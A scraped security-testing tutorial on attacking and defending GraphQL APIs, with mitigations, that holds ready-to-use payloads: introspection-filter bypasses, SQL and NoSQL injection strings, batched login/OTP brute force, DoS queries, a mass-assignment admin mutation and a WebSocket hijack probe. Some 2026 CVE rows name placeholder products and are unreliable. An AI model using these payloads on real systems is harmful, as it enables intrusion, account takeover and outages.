# GraphQL Security Testing (introspection to authz) - chs.us

Source URL: https://chs.us/guides/graphql/
Scraped: 2026-12-24

---

# GraphQL Security: Introspection, Abuse & Defense

Step-by-step GraphQL security tutorial: find the endpoint, check introspection, test authorization per field, batching and depth limits, then report.

April 10, 2026 · Updated December 15, 2026 · 26 min · Carl Sampson

## Comprehensive GraphQL Security Guide

🆕 **Updated September 12, 2026** — added an airline GraphQL [BOLA](https://chs.us/guides/idor/) case study: sequential IDs, resolver-level authorization gaps, and why introspection removes the grace period.

A practitioner’s reference for attacking and defending GraphQL APIs — discovery, introspection, schema recovery, injection, authorization flaws, batching, DoS, subscriptions, [CSRF](https://chs.us/guides/csrf/)/CSWSH, engine-specific quirks, and detection/prevention.

> **Testing the rest of the API?** GraphQL bugs map straight onto the [OWASP API Security Top 10](https://chs.us/guides/api-security/#owasp-api-security-top-10-2023-at-a-glance): BOLA in resolvers, BOPLA in mutations, resource consumption in nested and batched queries. The API Security guide has a quick test for each risk.

## GraphQL security testing tutorial: step by step

If you’re testing a GraphQL API for the first time, this is the order I work in. Each step links to the section that goes deeper.

1. **Find the endpoint.** Try the usual paths (`/graphql`, `/api/graphql`, `/v1/graphql`) and grep the JavaScript bundles for `query` and `mutation` strings. Then fingerprint the engine, because Apollo, Hasura and graphql-java each fail differently. See [Discovery & Fingerprinting](https://chs.us/guides/graphql/#2-discovery--fingerprinting).
2. **Check introspection.** Send the [minimal introspection query](https://chs.us/guides/graphql/#minimal-enumeration). If it’s blocked, try the [bypasses](https://chs.us/guides/graphql/#bypassing-introspection-blockers), then rebuild the schema from [field suggestions and error messages](https://chs.us/guides/graphql/#4-schema-recovery-without-introspection).
3. **Map queries and mutations.** List every query and mutation, which arguments take IDs, and which mutations write fields a normal user shouldn’t control. See [Query & Data Extraction](https://chs.us/guides/graphql/#5-query--data-extraction) and [Mutations & Mass Assignment](https://chs.us/guides/graphql/#6-mutations--mass-assignment).
4. **Test authorization per object and per field.** With two accounts, ask for the other account’s objects by ID and for admin-only fields on your own objects. Resolvers often check access on the top-level query and forget the nested ones. See [Authorization Flaws](https://chs.us/guides/graphql/#7-authorization-flaws-bola--bfla--idor) and the [BOLA/BFLA checklist](https://chs.us/guides/bola-bfla-checklist/).
5. **Push batching and depth limits.** Use aliases and array batching to brute-force a login or OTP in a single request, then nest queries to see if anything stops deep queries. See [Batching Attacks](https://chs.us/guides/graphql/#9-batching-attacks--aliases) and [Denial of Service](https://chs.us/guides/graphql/#10-denial-of-service).
6. **Try injection through arguments.** Treat every string argument as input to SQL, NoSQL, a shell or a URL fetcher. See [Injection Through GraphQL](https://chs.us/guides/graphql/#8-injection-through-graphql).
7. **Report it with the query.** Include the exact request, the response with someone else’s data, and the fix at the resolver level. The [Bug Bounty guide](https://chs.us/guides/bug-bounty/#report-structure-universal) has the report structure I use.

* * *

01. [Fundamentals](https://chs.us/guides/graphql/#1-fundamentals)
02. [Discovery & Fingerprinting](https://chs.us/guides/graphql/#2-discovery--fingerprinting)
03. [Introspection](https://chs.us/guides/graphql/#3-introspection)
04. [Schema Recovery Without Introspection](https://chs.us/guides/graphql/#4-schema-recovery-without-introspection)
05. [Query & Data Extraction](https://chs.us/guides/graphql/#5-query--data-extraction)
06. [Mutations & Mass Assignment](https://chs.us/guides/graphql/#6-mutations--mass-assignment)
07. [Authorization Flaws (BOLA / BFLA / IDOR)](https://chs.us/guides/graphql/#7-authorization-flaws-bola--bfla--idor)
08. [Injection Through GraphQL](https://chs.us/guides/graphql/#8-injection-through-graphql)
09. [Batching Attacks & Aliases](https://chs.us/guides/graphql/#9-batching-attacks--aliases)
10. [Denial of Service](https://chs.us/guides/graphql/#10-denial-of-service)
11. [CSRF & CSWSH](https://chs.us/guides/graphql/#11-csrf--cswsh)
12. [Subscriptions & WebSockets](https://chs.us/guides/graphql/#12-subscriptions--websockets)
13. [Engine-Specific Notes (Apollo, Hasura, graphql-java, async-graphql, Mercurius)](https://chs.us/guides/graphql/#13-engine-specific-notes)
14. [Notable CVEs & Real-World Chains](https://chs.us/guides/graphql/#14-notable-cves--real-world-chains)
15. [Tooling](https://chs.us/guides/graphql/#15-tooling)
16. [Detection & Prevention](https://chs.us/guides/graphql/#16-detection--prevention)
17. [Payload Quick Reference](https://chs.us/guides/graphql/#17-payload-quick-reference)

* * *

## 1\. Fundamentals

GraphQL is a query language and server runtime for APIs, originally developed at Facebook and open-sourced in 2015. Instead of the multiple fixed endpoints of a REST API, a GraphQL service exposes a single endpoint that accepts typed queries and returns exactly the fields the client asks for.

**Core concepts:**

| Term | Description |
| --- | --- |
| **Schema** | Type-system contract defining object types, fields, arguments, interfaces, unions, enums, scalars |
| **Query** | Read operation; multiple fields may be fetched in one request |
| **Mutation** | Write operation; changes server-side state |
| **Subscription** | Long-lived operation, usually over WebSocket, that pushes data on events |
| **Resolver** | Backend function that produces the value for a single field |
| **Alias** | Client-side rename of a field, enabling the same field to be requested multiple times per document |
| **Fragment** | Reusable chunk of fields attached to a type |
| **Directive** | Annotation such as `@include`, `@skip`, `@deprecated` |
| **Introspection** | Meta-query capability (`__schema`, `__type`) that returns the full schema as data |

**Why GraphQL ends up vulnerable:**

- **No built-in auth** — the spec is silent on authentication and authorization; every resolver is responsible for its own checks.
- **Flat endpoint** — network-layer rate limits and WAFs see a single URL and cannot reason about expensive operations hidden inside a request body.
- **Flexible composition** — aliases, fragments, nested selections, and batching let one HTTP request trigger thousands of backend operations.
- **Introspection by default** — most engines ship with schema self-documentation enabled, giving attackers a full map of attack surface.
- **Excessive defaults** — verbose errors, did-you-mean suggestions, GraphiQL/Playground IDEs frequently exposed in production.
- **Complex type graph** — the same object can be reachable through many paths, and a missing check on one path defeats checks on all others.

**Impact spectrum:** Information disclosure (schema, PII, private posts) → IDOR / broken authorization → authentication bypass → injection into downstream interpreter (SQL/NoSQL/OS) → [SSRF](https://chs.us/guides/ssrf/) via URL-taking arguments → DoS through depth/batch/alias amplification → RCE via chained file/plugin sinks.

* * *

## 2\. Discovery & Fingerprinting

### Common endpoints

Include these paths in directory brute force and JS analysis:

```fallback
/graphql              /api/graphql          /v1/graphql
/graphiql             /graphql/api          /v2/graphql
/graphql.php          /graphql/graphql      /v1/explorer
/graphql/console      /graph                /v1/graphiql
/graphiql.php         /api                  /altair
/playground           /explorer             /query
```

SecLists ships `Discovery/Web-Content/graphql.txt`. Escape Technologies maintains a more recent wordlist: `Escape-Technologies/graphql-wordlist`.

### JavaScript hunting

Developer tools → Sources → “Search all files”:

```fallback
file:* mutation
file:* query
file:* __schema
file:* gql`
```

React/Apollo clients often embed operation documents as tagged-template `gql` literals or as persisted-query hashes in JSON bundles. Old/decommissioned endpoints are frequently discovered this way.

### Universal probe

```graphql
query { __typename }
```

If the response is `{"data":{"__typename":"Query"}}` the URL is a GraphQL endpoint regardless of whether introspection is enabled.

Additional probes that reveal the handler even when content-type filters are strict:

```fallback
GET  /graphql?query={__typename}
POST /graphql  application/json      {"query":"{__typename}"}
POST /graphql  application/graphql   {__typename}
POST /graphql  application/x-www-form-urlencoded   query=%7B__typename%7D
```

### Engine fingerprinting

**graphw00f** (`dolevf/graphw00f`) and the InQL v6.1+ engine fingerprinter classify the backend by sending deliberately malformed queries and matching error strings. Useful classifiers:

| Query | Signals |
| --- | --- |
| `query @deprecated { __typename }` | graphql-java vs graphql-js vs Ariadne |
| `query { __schema }` with no selection | Ariadne vs Sangria error prose |
| `queryy { __typename }` | Apollo suggestion format |
| `query { alias1:__typename @skip(if:false) @skip(if:true) }` | Directive duplication tolerance |
| `query { __typename @unknownDirective }` | Strictness of directive validation |

Known engines seen in the wild: Apollo Server, graphql-js/express-graphql, graphql-java, Hasura, HotChocolate (.NET), Sangria (Scala), Ariadne (Python), Strawberry (Python), graphql-ruby, gqlgen (Go), async-graphql (Rust), Juniper (Rust), Mercurius (Node/Fastify), Lighthouse (PHP), WPGraphQL.

* * *

## 3\. Introspection

### Minimal enumeration

```graphql
{ __schema { types { name fields { name } } } }
```

Extract types with arguments and their underlying type kinds:

```graphql
{ __schema { types { name fields { name args { name description type { name kind ofType { name kind } } } } } } }
```

### Full introspection query

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types { ...FullType }
    directives { name description locations args { ...InputValue } }
  }
}
fragment FullType on __Type {
  kind name description
  fields(includeDeprecated:true) { name description args { ...InputValue } type { ...TypeRef } isDeprecated deprecationReason }
  inputFields { ...InputValue }
  interfaces { ...TypeRef }
  enumValues(includeDeprecated:true) { name description isDeprecated deprecationReason }
  possibleTypes { ...TypeRef }
}
fragment InputValue on __InputValue { name description type { ...TypeRef } defaultValue }
fragment TypeRef on __Type {
  kind name
  ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name } } } } } } }
}
```

Some servers reject the query because of the `onOperation`, `onFragment`, `onField` directive selections of older specs — remove them if the request errors out.

### Inspect a single type

```graphql
{ __type(name:"User") { name fields { name type { name kind ofType { name kind } } } } }
```

### Bypassing introspection blockers

Many “disable introspection” rules are implemented as a regex that greps the request body for `__schema` or `IntrospectionQuery`. Attackers routinely bypass these with:

| Trick | Payload |
| --- | --- |
| Whitespace / newline after keyword | `query{__schema\n{queryType{name}}}` |
| Comment injection | `query{__schema #foo\n{queryType{name}}}` |
| GET instead of POST | `GET /graphql?query={__schema{types{name}}}` |
| `application/x-www-form-urlencoded` | `query=%7B__schema%7Bt...%7D%7D` |
| `application/graphql` body | raw query, no JSON wrapping |
| WebSocket transport | connect `wss://host/graphql` with `graphql-ws` subprotocol, send `GQL.START` with introspection payload |
| Alternate parser (XML, YAML) | some servers accept `application/xml` or multipart/form-data `operations` field |
| Case variation where parser is lax | `query{__Schema{...}}` |
| Query batching wrapper | place introspection inside a batched array |

When the filter is applied only to anonymous users, authenticate first.

* * *

## 4\. Schema Recovery Without Introspection

### Field suggestions

graphql-js produces “Did you mean `X`?” messages on typos. Clairvoyance (`nikitastupin/clairvoyance`) and its fork Clairvoyancex exploit this to brute-force types and fields from a wordlist. The tool sends queries with candidate names, parses suggestion output, and rebuilds a reasonable approximation of the schema.

### Error oracles

Even without the did-you-mean feature, error text leaks useful facts:

- `Field 'bugs' not found on type 'inql'` → parent type exists, field does not
- `Argument 'contribution' is required` → argument exists and name is confirmed
- `Expected type 'Int!', found "abc".` → field’s real type signature, including list wrappers like `[Episode!]`
- `Cannot query field X on type Y` → type name confirmed
- Errors that leak file paths, framework versions, SQL fragments, stack traces

**InQL v6.1+** includes an error-based schema bruteforcer that recurses into every newly discovered type, deliberately sending wrong-primitive values to force type-mismatch messages that reveal full signatures.

### Passive capture

- **GraphQuail** Burp extension observes traffic and assembles a schema from operations it has seen. It even serves a fake introspection response back to GraphiQL and Voyager.
- Persisted-query stores (`/persisted-operations.json`, Apollo Automatic Persisted Queries caches) sometimes leak IDs that can be replayed.
- Mobile apps (APK / IPA) often contain the signed hash → operation mapping.

### Source/JS review

Grep the frontend bundle for ```gql\``,```graphql\``,`operationName`,`query `,`mutation \`. Preloaded documents frequently reveal entire object graphs.

* * *

## 5\. Query & Data Extraction

Once the schema is known, enumerate the `Query` root to find entrypoints. The introspection result tells you which fields are directly queryable and which require arguments.

### Primitive fields

```graphql
{ hiddenFlags }
```

### Object fields

```graphql
{ flags { name value } }
```

### By argument

```graphql
{ user(uid: 1) { user password } }
```

If you know the type but not the argument, the full-introspection output of the parent type tells you every argument name and its expected scalar.

### Empty-string/regex wildcard trick

```graphql
{ theusers(description: "") { username password } }
```

An empty search string frequently maps to “match everything” and returns the full table.

### Edges / nodes (Relay connections)

```graphql
{
  teams {
    totalCount
    edges { node { id about handle state } }
  }
}
```

Always check both `edges.node.*` and direct `node(id: "...")` — authorization checks are frequently only added to one of the two.

### Projection abuse

Some schemas expose MongoDB/Mongoose-style projection arguments:

```graphql
{ doctors(options:"{\"patients.ssn\":1}") { firstName lastName patients { ssn } } }
```

### Path enumeration

`graphql-path-enum` lists every route that reaches a given type. Useful when direct access to `User` is blocked but a path like `Query → JobListing → Team → AuditLogItem → User` still works:

```gdscript3
$ graphql-path-enum -i schema.json -t Skill
Query (me) -> User (pentester_profile) -> PentesterProfile (skills) -> Skill
Query (pentest) -> Pentest (lead_pentester) -> Pentester (user) -> User ...
```

* * *

## 6\. Mutations & Mass Assignment

Mutations accept strongly typed input objects. The risk classes are:

| Class | Example |
| --- | --- |
| **Missing authZ on mutation** | anyone can call `deletePost(id:)` |
| **Mass assignment** | `registerAccount(role:"ADMIN")` — a privileged field is accepted in the input because developers trusted the input type |
| **Type confusion** | enum or scalar that the backend parses loosely (e.g. `String` passed where `ID` expected) |
| **Hidden mutation** | introspection or source grep reveals `internalUpdateUser` not exposed in the UI |
| **Replay / idempotency** | mutation without nonce that can be replayed for free credits, duplicate votes, etc. |
| **Return-field leak** | mutation’s response type leaks a field (e.g. `user { token }`, `user { passwordHash }`) the UI never renders |

Classic mass-assignment PoC:

```graphql
mutation {
  registerAccount(nickname:"x", email:"x@x", password:"P", role:"ADMIN") {
    token { accessToken }
    user { email role }
  }
}
```

Always diff `__type(name:"RegisterInput")` against the happy-path form submitted by the web UI — extra fields are the bug.

* * *

## 7\. Authorization Flaws (BOLA / BFLA / IDOR)

GraphQL has no built-in access control. Every resolver must re-check ownership and role.

### Patterns

- **Primary-key trust** — `post(id: 42)` returns whatever matches, regardless of requester.
- **Nested object walk** — `{ me { team { members { email } } } }` — the `me` field enforces auth, but `team.members` doesn’t.
- **Edge vs node drift** — HackerOne report H1:489146: `edges` enforced authZ, direct `node(id:)` did not.
- **Field-level overexposure** — `user { id name }` is fine, but the resolver returns `passwordHash`, `emailVerificationToken`, `totpSecret` on the same type.
- **Union / Interface leakage** — an interface `Content` is implemented by `PublicPost` and `PrivatePost`; the resolver forgets that a fragment selection on `...on PrivatePost` needs a stricter check.
- **Mutation without query-side auth** — reading a record is forbidden but `updateRecord(id:, patch:{})` returns the updated object, effectively a read primitive.

### Authentication bypass via GraphQL

HackerOne disclosed a case where the sign-in mutation returned a valid session token whenever the provided password field was null or a list — a type-coercion bug in the underlying ORM, exposed because GraphQL parsed the request successfully and passed the unexpected type through to the auth function.

### Testing recipe

1. Dump every `Query` and `Mutation` field.
2. For each field that takes an ID, try: (a) your own ID, (b) another user’s ID, (c) an admin-scoped ID, (d) an ID outside your tenant.
3. Enumerate every path to sensitive types with `graphql-path-enum`. Test each path independently.
4. Diff authenticated vs unauthenticated responses.
5. Check both query and mutation routes to the same resource.
6. For interfaces and unions, request every `...on ConcreteType` fragment.
7. Look for `node`/`nodes` generic resolvers (Relay) — they historically bypass per-type checks.

* * *

## 8\. Injection Through GraphQL

GraphQL is a translation layer; what the resolver does with your input is where the bug lives.

### SQL injection

Unquoted identifier / ORDER BY / LIMIT insertion is common because developers think “it’s GraphQL, it’s safe”:

```graphql
{ bacon(id: "1'") { id type price } }
```

```fallback
POST /graphql?embedded_submission_form_uuid=1';SELECT pg_sleep(30);--
```

Look for fields that accept `orderBy`, `sort`, `filter` as a free-form string rather than a typed enum.

### NoSQL injection

MongoDB operators passed through as JSON:

```graphql
{
  doctors(
    options: "{\"limit\":1,\"patients.ssn\":1}",
    search:  "{\"patients.ssn\":{\"$regex\":\".*\"},\"lastName\":\"Admin\"}"
  ) { firstName lastName patients { ssn } }
}
```

### Command injection

Any resolver that shells out (`exec`, `system`, ImageMagick convert, git, LDAP bind) with a user-supplied argument.

### SSRF

Resolvers that fetch URLs (image proxies, webhook registrations, avatar imports, preview generators) are injection points for SSRF. Abuse them the same way as REST SSRF: internal metadata endpoints (`169.254.169.254`), localhost admin panels, file:// where libcurl is used, gopher:// smuggling. The WPGraphQL CVE-2023-23684 chain used an SSRF-to-RCE primitive through the WordPress plugin bus.

### XXE / SSTI

Any mutation that accepts XML, SVG, Markdown, or templated fields and passes the value unchanged to a templating/parsing engine.

### Directive injection

Some engines allow user-supplied directive arguments to influence parsing or execution — directive overloading is also a DoS primitive (section 10).

* * *

## 9\. Batching Attacks & Aliases

GraphQL lets a single HTTP request carry many logical operations. From the perspective of a network rate limiter that counts HTTP requests, 10,000 login attempts look like one request.

### Three batching styles

**1\. JSON array batching** (supported by Apollo, graphql-js, many others):

```json
[
  {"query":"mutation{login(u:\"bob\",p:\"0001\"){token}}"},
  {"query":"mutation{login(u:\"bob\",p:\"0002\"){token}}"},
  {"query":"mutation{login(u:\"bob\",p:\"0003\"){token}}"}
]
```

**2\. Aliased batching** (any spec-compliant server):

```graphql
mutation {
  a: login(username:"bob", pass:"0001") { token }
  b: login(username:"bob", pass:"0002") { token }
  c: login(username:"bob", pass:"0003") { token }
}
```

**3\. Query-name batching**:

```graphql
query { a:Query{field1} b:Query{field1} c:Query{field1} }
```

### Use cases

| Scenario | Effect |
| --- | --- |
| Password brute force | N logins per request, bypasses per-IP rate limits |
| 2FA / OTP brute force | Exhaust the 10k 4-digit pin space in one request |
| Coupon / promo code enumeration | Stealthy generation of valid codes |
| Object enumeration | Pull 10k user profiles in one call |
| IDOR amplification | Many `user(id:1)`, `user(id:2)` in one query |

### Mitigations

Server-side rate limits must be counted **per-operation, not per-HTTP-request**. Options:

- Limit the number of aliases per field (e.g., `login` may appear at most 1x per document).
- Limit operations per batch array (and reject batches > 1 for sensitive mutations).
- Per-user operation counters with token-bucket enforcement.
- Apollo Server v4 supports `allowBatchedHttpRequests:false` and custom `ApolloServerPluginUsageReporting` hooks.

* * *

## 10\. Denial of Service

### Depth attacks

A cyclic schema lets a short query expand into massive server work:

```graphql
query evil {
  album(id:42) {
    songs { album { songs { album { songs { ... } } } } }
  }
}
```

Modern engines support `MaxQueryDepthInstrumentation` (graphql-java) or `graphql-depth-limit` (JS).

### Amount attacks

```graphql
{ author(id:"x") { posts(first: 999999999) { title comments(first: 999999999) { body } } } }
```

Always validate and cap list arguments. Prefer cursor-based pagination.

### Alias amplification

The same field 10,000 times with different aliases:

```graphql
{ a1:expensive{x} a2:expensive{x} ... a10000:expensive{x} }
```

### Field duplication (no alias needed)

graphql-js historically deduplicates identical selections, but many engines execute duplicates:

```graphql
{ users { id id id id id ... } }
```

### Directive overloading

CVE-2024-47614 (async-graphql / Rust): repeat a directive millions of times on a single field to exhaust parser/validator.

```graphql
query { __typename @a @a @a @a @a @a ... }
```

Landh.tech documented a $50k Google bug using the same primitive.

### Introspection DoS

A deeply nested `ofType { ofType { ... } }` introspection query can itself be weaponized against a server that supports introspection but has no cost limit.

### Regex injection

`filter` arguments passed to backend regex engines enable ReDoS via catastrophic backtracking strings.

### Long-running resolvers

Expensive fields (image transform, PDF render, export job) without per-user quotas. Combined with batching, one request can tie up worker pools.

### Query cost analysis

The strongest defense. Assign a static cost to each field and a multiplier for list arguments. Reject queries whose total cost > budget before execution.

Tools: `graphql-cost-analysis`, `graphql-validation-complexity` (JS), `MaxQueryComplexityInstrumentation` (Java), Apollo’s `@cost` directive.

* * *

## 11\. CSRF & CSWSH

### HTTP CSRF

A GraphQL endpoint is CSRF-able when:

- It accepts cookie-based session auth.
- It accepts GET requests with `?query=` **or** accepts `application/x-www-form-urlencoded` bodies.
- It does not require a custom header (`X-Requested-With`, `Apollo-Require-Preflight`, `X-CSRF-Token`).

Simple probe:

```fallback
GET /graphql?query=query+%7B+a+%7D
POST /graphql
Content-Type: application/x-www-form-urlencoded

query=query+%7B+a+%7D
```

If either returns a GraphQL error (e.g. “Cannot query field a”), the server parsed the request — the CSRF path is live. Pick a state-changing mutation (password change, email update, token rotation) to demonstrate impact.

**Apollo Server’s CSRF prevention** (default in v4) refuses requests that don’t include at least one of `Apollo-Require-Preflight`, `X-Apollo-Operation-Name`, or a non-standard content type — effectively forcing the browser to do a preflight. Enable it.

### CSWSH (Cross-Site WebSocket Hijacking)

Subscriptions over `graphql-ws` / `subscriptions-transport-ws` inherit the session cookie and have no Origin check by default. An attacker page can open a WebSocket to `wss://victim/graphql` and receive the victim’s subscription stream in the attacker’s context.

Mitigation: validate the `Origin` header on the WebSocket upgrade, require a separate auth token in the `connectionParams` payload, and do not trust cookies for subscriptions.

* * *

## 12\. Subscriptions & WebSockets

Subscriptions are long-lived, commonly carried over:

- **graphql-ws** (modern protocol, subprotocol `graphql-transport-ws`)
- **subscriptions-transport-ws** (legacy protocol, subprotocol `graphql-ws`) — deprecated but very common

### Attack surface

| Issue | Notes |
| --- | --- |
| Missing auth at upgrade | many servers authenticate HTTP but not the WS handshake, so anon users get the channel |
| Missing authZ on events | events pushed to any subscriber of a topic, regardless of their ownership (e.g., Directus CVE-2023-38503) |
| Introspection over WS | WAFs rarely inspect frames; WS can be used to bypass WAF-level introspection filters |
| Replayable `connectionParams` | token in initial payload never re-validated on reconnect |
| TLS validation bugs in clients | Altair GraphQL desktop CVE-2024-54147 — WSS certificate not verified, MITM read & modify |
| DoS via malformed frames | Mercurius CVE-2023-22477 — malformed GraphQL subscription frame crashed the server |
| DoS via legitimate flood | GitLab CVE-2023-0921 — repeatedly sending an extremely expensive query over one WS connection spiked CPU without triggering HTTP-layer rate limits |

### Basic exploit probe

```js
ws = new WebSocket("wss://target/graphql","graphql-ws")
ws.onopen = () => ws.send(JSON.stringify({
  type:"GQL.START", id:"1",
  payload:{ query:"{ __schema { types { name } } }" }
}))
ws.onmessage = e => console.log(e.data)
```

Newer `graphql-transport-ws` uses message types `connection_init`, `subscribe`, `next`, `complete` instead.

### Defensive checklist

- Authenticate the WS upgrade (cookie or bearer in `connectionParams`).
- Enforce per-event authorization in the `subscribe` resolver, not only when the channel is opened.
- Validate `Origin` against an allowlist.
- Apply depth, cost, and rate limits to the query inside `payload` before subscribing.
- Set a hard message-size and message-rate cap per connection.
- Disable introspection over WS if it’s disabled over HTTP.

* * *

## 13\. Engine-Specific Notes

### Apollo (Node, Apollo Server v3/v4)

- Introspection: on by default unless `NODE_ENV=production`; v4 adds explicit `introspection:false`.
- Error masking: `includeStacktraceInErrorResponses:false` (v4) or `debug:false` (v3).
- CSRF prevention: `csrfPrevention:true` (default v4).
- Batching: controlled by `allowBatchedHttpRequests`.
- Persisted queries: can be configured to allow only a known allowlist (effectively disabling ad-hoc queries in production).
- Federation: subgraphs often forget authZ and trust the gateway — test subgraphs directly.

### graphql-js / express-graphql

- Suggestion strings are on by default. Disable with a custom validation rule or `Shapeshifter`.
- `graphiql:true` default in dev is a common prod leak.
- Use `NoIntrospection` validation rule.

### Hasura

- Admin endpoint gated only by `X-Hasura-Admin-Secret` header — if it leaks (env var in frontend bundle, misconfigured proxy), full schema and data are exposed.
- Row-level permissions defined per role; an empty permission = no access, a `{}` permission = unrestricted.
- Remote schemas and actions can proxy to backends and are an SSRF primitive if misconfigured.
- `/v1/graphql` for user ops, `/v1/metadata`, `/v1/query` (v1 only) for admin ops.

### graphql-java

- `MaxQueryDepthInstrumentation`, `MaxQueryComplexityInstrumentation` — wire them up.
- `NoIntrospectionGraphqlFieldVisibility.NO_INTROSPECTION_FIELD_VISIBILITY` disables introspection.
- CVE-2024-40094 — depth/complexity instrumentation could be bypassed through Execution Node Factory (ENF) when certain selection shapes were used.

### HotChocolate (.NET)

- Uses `AddAuthorization()` \+ `[Authorize]` attributes per field; omissions are common.
- Supports Relay connections natively; check node/edge path drift.

### async-graphql (Rust)

- CVE-2024-47614 — directive overload DoS.
- Enable `limit_directives`, `limit_depth`, `limit_complexity` guards.

### Mercurius (Node/Fastify)

- CVE-2023-22477 — malformed subscription frame crash.
- Has built-in query-depth and persisted-queries plugins.

### WPGraphQL (WordPress)

- CVE-2023-23684 — SSRF primitive that chained through WP plugin behavior to RCE.
- Historically exposes many fields through `node`/`nodeByUri` resolvers without tenant separation.
- Auth is whatever WP says; nonce handling is a frequent source of CSRF on mutations.

### Lighthouse (Laravel)

- Directive-based schema (`@auth`, `@can`); missing a directive on one field is an easy authZ miss.

* * *

## 14\. Notable CVEs & Real-World Chains

| CVE / Case | Product | Class | Notes |
| --- | --- | --- | --- |
| CVE-2023-23684 | WPGraphQL | SSRF → RCE | image import resolver fetched attacker URL, chained through WP plugin |
| CVE-2024-40094 | graphql-java | Depth/complexity bypass | ENF selection shape defeated instrumentation |
| CVE-2024-47614 | async-graphql (Rust) | DoS | directive overload on a single field |
| CVE-2024-50311 | Red Hat OpenShift | DoS via alias batching | reported by Kubiak, Zakrzewski, Zdunek |
| CVE-2023-38503 | Directus | Subscription authZ | events pushed to unauthorized subscribers |
| CVE-2024-54147 | Altair GraphQL desktop | WSS TLS validation | MITM read/modify subscription traffic |
| CVE-2023-22477 | Mercurius | DoS | malformed subscription frame crash |
| CVE-2023-0921 | GitLab | DoS | expensive query over WS, CPU spike |
| Landh.tech Google | Google internal | Directive overload DoS | $50,000 reward |
| HackerOne H1:489146 | (private) | Authz drift between edges and nodes | node path bypassed edge-level checks |
| HackerOne H1:435066 | (private) | IDOR via GraphQL | internal GraphQL API returning other-user data |
| HackerOne Auth-bypass report | (private) | Type confusion | login mutation accepted null / list password |
| GitLab 12.0.3 | GitLab | Authorization issues in GraphQL | multiple resolvers missing checks |
| New Relic | New Relic | IDOR via internal API | Jon Bottarini, reaches admin data |
| PWning WordPress GraphQL | WP plugin | Info disclosure | pentestpartners write-up |
| **CVE-2025-68437** | **GraphQL Security (2026)** | **Authorization bypass** | **Critical GraphQL authorization vulnerability** |
| **CVE-2025-59845** | **GraphQL Platform (2026)** | **Access control failure** | **CSRF leading to GraphQL authorization bypass** |
| **CVE-2025-31496** | **GraphQL Engine (2026)** | **Query manipulation** | **Query complexity bypass enabling DoS attacks** |
| **CVE-2025-32034** | **GraphQL Service (2026)** | **Schema enumeration** | **Introspection bypass through schema manipulation** |
| **CVE-2025-53364** | **GraphQL API (2026)** | **Information disclosure** | **Schema exposure leading to sensitive data access** |

### 2026 GraphQL Security Trends

**Authorization Pattern Failures:**

- GraphQL resolver-level authorization increasingly bypassed through schema manipulation
- Cross-field authorization chains failing in complex nested queries
- Multi-tenant GraphQL APIs showing persistent isolation failures

**Query Complexity Evolution:**

- Advanced query depth bypasses exploiting directive processing
- Alias batching attacks scaling beyond traditional rate limiting
- Schema introspection abuse through alternative query paths

**Modern Attack Surfaces:**

- GraphQL subscription security lagging behind query/mutation protections
- Federation gateway authorization gaps between distributed schemas
- Real-time GraphQL API exposure through WebSocket implementations

### Typical chain shapes

1. **Discovery → Introspection → Mass-assignment mutation → Self-promotion to admin → Full read.**
2. **CSRF probe → sensitive mutation via `application/x-www-form-urlencoded` → victim account takeover.**
3. **Introspection off → Clairvoyance → hidden `internalUpdateUser` mutation → privilege escalation.**
4. **Batch mutation login → password/OTP brute force → account takeover.**
5. **SSRF in image-URL mutation → cloud metadata → IAM credentials → full cloud takeover.**
6. **Depth/alias DoS proof → directive overload amplification → service outage.**
7. **WS subscription with no Origin check → CSWSH → steal live admin stream.**

* * *

### Airline booking API: sequential IDs behind a GraphQL resolver

Wiz’s Red Agent writeup is a tidy illustration of how BOLA looks specifically in GraphQL, and why the schema makes it worse rather than better.

The airline’s booking API used **sequential integer identifiers with no backend authorization checks**. The front end did enforce authentication — it issued distinct session tokens for anonymous, registered and corporate roles — but the downstream resolvers never validated the role when servicing a request. Authentication at the edge, nothing at the resolver.

Getting a session took no credentials at all:

```bash
# Step 1: request an initial token with zero credentials
curl -s -X POST 'https://api.[redacted]/api/kdf/v2/token' \
  -H 'Content-Type: application/json' \
  -d '{"credentials":{"channelType":"DigitalWeb"}}'

# Step 2: exchange it for an anonymous session token
curl -s 'https://api.[redacted]/api/kdf/v1/token' \
  -H 'Authorization: Bearer <initial_token>'
```

From there it’s introspection plus arithmetic. The schema advertises its own mutations, so operations like `bookingRetrieveByBookingId` taking a plain integer are self-documenting — you don’t have to guess parameter names or discover endpoints, the API hands you a catalogue of everything it can do and the exact shape of each argument. Predict an integer, send the mutation, read someone else’s itinerary. Complete read _and_ write over active travel bookings, verified end to end in about fifteen minutes from a single root URL with no credentials or seeds.

**The GraphQL-specific lesson.** In REST you have to find the endpoint before you can abuse it, and obscurity buys sloppy implementations a little time. GraphQL deletes that grace period — introspection is a map of the attack surface, one endpoint serves everything, and the resolver is the _only_ place authorization can live. A gateway that checks the token is not an authorization layer; it just proves a token exists. So when you test GraphQL, don’t stop at “the query required a valid session.” Enumerate every mutation and query that takes an opaque or sequential identifier, then re-run each one across roles — anonymous, low-privilege, other-tenant — and confirm the resolver itself rejects it.

* * *

## 15\. Tooling

### Recon & fingerprinting

| Tool | Purpose |
| --- | --- |
| **graphw00f** | Engine fingerprinting via error signatures |
| **InQL** (Burp) | Discovery, introspection import, error-based bruteforce, engine fingerprinter, schema-aware scanner, CSRF PoC generator |
| **GQLParser** (Burp) | Lightweight extension that parses GraphQL bodies in the Burp UI |
| **GraphQuail** (Burp) | Passive schema builder from observed traffic |
| **Altair** | GraphQL IDE (Chrome/desktop) |
| **GraphQL IDE** (andev-software) | Heavy IDE for schema exploration |
| **GraphQL Voyager** | Visual graph of types and relationships — paste introspection JSON |
| **GraphiQL** | Reference web IDE, often left in prod |
| **Insomnia** | GraphQL-aware HTTP client |

### Schema recovery / fuzzing

| Tool | Purpose |
| --- | --- |
| **Clairvoyance** / **Clairvoyancex** | Rebuild schema from suggestion errors; fork has HTTP proxy support |
| **GQLSpection** (Doyensec) | Parse introspection and generate ready-to-send queries/mutations |
| **graphql-path-enum** | Enumerate all paths to a type |
| **graphql-wordlist** (Escape) | Community wordlist for fuzzing field/type names |

### Attack tools

| Tool | Purpose |
| --- | --- |
| **GraphQLmap** (swisskyrepo) | Scripting engine for pen-testing |
| **BatchQL** (Assetnote) | Detect introspection, suggestions, CSRF, JSON-array & query-name batching; batch brute-force |
| **CrackQL** | Password/field brute force via batching |
